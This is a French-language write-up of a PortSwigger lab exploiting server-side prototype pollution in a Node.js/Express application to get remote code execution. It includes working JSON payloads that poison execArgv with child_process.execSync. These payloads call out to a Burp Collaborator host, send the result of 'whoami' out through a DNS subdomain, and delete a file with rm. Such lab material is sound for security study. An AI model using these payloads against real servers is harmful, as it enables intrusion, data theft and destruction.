---
icon: code-branch
---

# Exécution de code à distance via pollution de prototype côté serveur

### Remote code execution via server-side prototype pollution

{% embed url="https://portswigger.net/web-security/prototype-pollution/server-side/lab-remote-code-execution-via-server-side-prototype-pollution" %}

#### Contexte du lab

* Application basée sur **Node.js** et le framework **Express**.
* Vulnérabilité : **server-side prototype pollution** car l’application fusionne de manière non sécurisée une entrée contrôlée par l’utilisateur dans un objet JavaScript côté serveur.
* Objectif : polluer `Object.prototype` afin d’injecter des commandes système qui seront ensuite exécutées par le serveur, puis **supprimer** `/home/carlos/morale.txt`.
* Connexion fournie : `wiener:peter` (dans ce lab, on a déjà des privilèges élevés et l’accès aux fonctionnalités admin).

#### Point d’entrée vulnérable : mise à jour d’adresse

On observe que la fonctionnalité _update address_ accepte un JSON.\
On peut y inclure une pollution via `constructor.prototype` (preuve que la fusion est dangereuse) :

```json
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "bgJz500ntJpShWGP0Lq8QWkZ3nvDb0BX",
  "constructor": {
    "prototype": {
      "test": "false",
      "json spaces": 1
    }
  }
}
```

<figure><img src="../../.gitbook/assets/{A110A476-C52E-4EBA-8666-BE17800929A6}.png" alt="" width="506"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{1BE9946C-010D-4784-89B3-830CB89FFC7D}.png" alt=""><figcaption></figcaption></figure>

#### Fonctionnalité “gadget” : Maintenance jobs (admin)

En tant qu’admin, on voit un bouton **Run maintenance jobs**.

Quand on clique, l’application exécute des tâches (ex : cleanup) et affiche :

* _Database cleanup_ → succès
* _Filesystem cleanup_ → succès

Le client envoie un JSON similaire :

```json
{
  "csrf": "L7LME4ZyzauaCTOU9Nc4P0ZdaHHcCYYO",
  "sessionId": "bgJz500ntJpShWGP0Lq8QWkZ3nvDb0BX",
  "tasks": [
    "db-cleanup",
    "fs-cleanup"
  ]
}
```

Et le serveur répond avec :

```json
{
  "results": [
    {
      "name": "db-cleanup",
      "description": "Database cleanup",
      "success": true
    },
    {
      "name": "fs-cleanup",
      "description": "Filesystem cleanup",
      "success": true
    }
  ]
}
```

Observation clé : en arrière-plan, il semble qu’un process Node.js lance ces tâches via un mécanisme du type **child\_process**.

{% embed url="https://nodejs.org/api/child_process.html" %}

#### Exploitation : injecter des arguments Node via `execArgv`

Dans Node.js, certaines exécutions peuvent passer des arguments au runtime via `execArgv`.\
Idée : polluer `Object.prototype.execArgv` pour injecter un `--eval=...` qui exécute une commande système via `child_process.execSync`.

```javascript
--eval=require('child_process').execSync('id')
```

Payload utilisé (test de callback vers Burp Collaborator via `curl`) :

```json
"__proto__": {
    "execArgv":[
        "--eval=require('child_process').execSync('curl https://m2pugey17it1s1cdpbfmc54tuk0co5cu.oastify.com')"
    ]
}
```

Ensuite, on déclenche **Run maintenance jobs** pour forcer l’application à lancer le process qui réutilise `execArgv`.

<figure><img src="../../.gitbook/assets/{6C7A09B8-0D1A-4939-863D-64C5072F78DA}.png" alt=""><figcaption></figcaption></figure>

On reçoit bien une requête sur le Collaborator → exécution confirmée.

<figure><img src="../../.gitbook/assets/{357004E2-A11A-47DE-9808-4088989EB857}.png" alt=""><figcaption></figcaption></figure>

#### Vérification du contexte : exfiltrer `whoami`

On peut exfiltrer le user via un sous-domaine dynamique :

{% code overflow="wrap" %}
```json
"--eval=require('child_process').execSync('curl https://$(whoami).m2pugey17it1s1cdpbfmc54tuk0co5cu.oastify.com')"
```
{% endcode %}

Réception : `carlos`

<figure><img src="../../.gitbook/assets/{633F34DC-A198-4695-BFBE-B6A04D61C317}.png" alt=""><figcaption></figcaption></figure>

#### Étape finale : suppression du fichier demandé

On envoie une pollution propre avec la commande de suppression :

```json
{
  "address_line_1": "Wiener HQ",
  "address_line_2": "One Wiener Way",
  "city": "Wienerville",
  "postcode": "BU1 1RP",
  "country": "UK",
  "sessionId": "bgJz500ntJpShWGP0Lq8QWkZ3nvDb0BX",
  "__proto__": {
    "execArgv": [
      "--eval=require('child_process').execSync('rm /home/carlos/morale.txt')"
    ]
  }
}
```

Puis on relance **Maintenance jobs** pour déclencher l’exécution.

Résultat attendu : le fichier `/home/carlos/morale.txt` est supprimé et le lab est validé.
